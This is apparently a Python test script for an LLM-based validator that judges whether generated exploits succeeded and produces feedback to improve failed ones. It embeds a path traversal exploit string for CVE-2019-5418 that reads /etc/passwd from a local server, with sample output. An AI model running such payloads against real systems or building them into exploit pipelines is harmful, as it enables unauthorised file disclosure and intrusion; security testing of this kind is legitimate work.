#!/usr/bin/env python3
"""
Test script for LLM Validator.

Tests the new LLM-driven validation without running full pipeline.
"""

import asyncio
from src.agents.llm_validator import get_llm_validator


async def test_llm_validator():
    """Test LLM validator with sample data."""
    print("=" * 60)
    print("Testing LLM Validator")
    print("=" * 60)

    # Initialize validator
    validator = get_llm_validator()

    print("\n1. Initializing LLM validator...")
    if validator.initialize():
        print("   ✓ LLM validator initialized successfully")
    else:
        print("   ✗ LLM validator initialization failed (check API key)")
        print("   → Will use fallback validation")

    # Test Case 1: Successful Path Traversal Exploit
    print("\n2. Testing successful path traversal exploit...")

    exploit_code = '''
import requests
target_url = "http://localhost:8080"
payload = "../../../../../../../etc/passwd"
response = requests.get(f"{target_url}/files/{payload}")
if "root:x:0:0:" in response.text:
    print("SUCCESSFUL: Retrieved /etc/passwd")
    print(response.text[:200])
else:
    print("FAILED")
'''

    stdout_success = '''
SUCCESSFUL: Retrieved /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
'''

    result = validator.analyze_execution_result(
        cve_id="CVE-2019-5418",
        vulnerability_type="path_traversal",
        description="Rails path traversal vulnerability allowing arbitrary file read",
        exploit_code=exploit_code,
        stdout=stdout_success,
        stderr="",
        exit_code=0,
    )

    print(f"   Success: {result['success']}")
    print(f"   Confidence: {result['confidence']:.2f}")
    print(f"   Evidence: {result['evidence'][:2]}")
    print(f"   Reasoning: {result['reasoning'][:100]}...")

    # Test Case 2: Failed Exploit
    print("\n3. Testing failed exploit...")

    stdout_failure = '''
FAILED: Connection refused
Error: Could not connect to target
'''
    stderr_failure = '''
ConnectionRefusedError: [Errno 111] Connection refused
'''

    result = validator.analyze_execution_result(
        cve_id="CVE-2019-5418",
        vulnerability_type="path_traversal",
        description="Rails path traversal vulnerability allowing arbitrary file read",
        exploit_code=exploit_code,
        stdout=stdout_failure,
        stderr=stderr_failure,
        exit_code=1,
    )

    print(f"   Success: {result['success']}")
    print(f"   Confidence: {result['confidence']:.2f}")
    print(f"   Failure Reasons: {result['failure_reasons'][:2]}")
    print(f"   Suggestions: {result['suggested_improvements'][:2]}")

    # Test Case 3: Failure Feedback Generation
    print("\n4. Testing failure feedback generation...")

    feedback = validator.generate_failure_feedback(
        cve_id="CVE-2019-5418",
        vulnerability_type="path_traversal",
        exploit_code=exploit_code,
        validation_result=result,
    )

    print(f"   Feedback length: {len(feedback)} chars")
    print(f"   First 200 chars: {feedback[:200]}...")

    print("\n" + "=" * 60)
    print("LLM Validator Test Complete")
    print("=" * 60)


if __name__ == "__main__":
    asyncio.run(test_llm_validator())
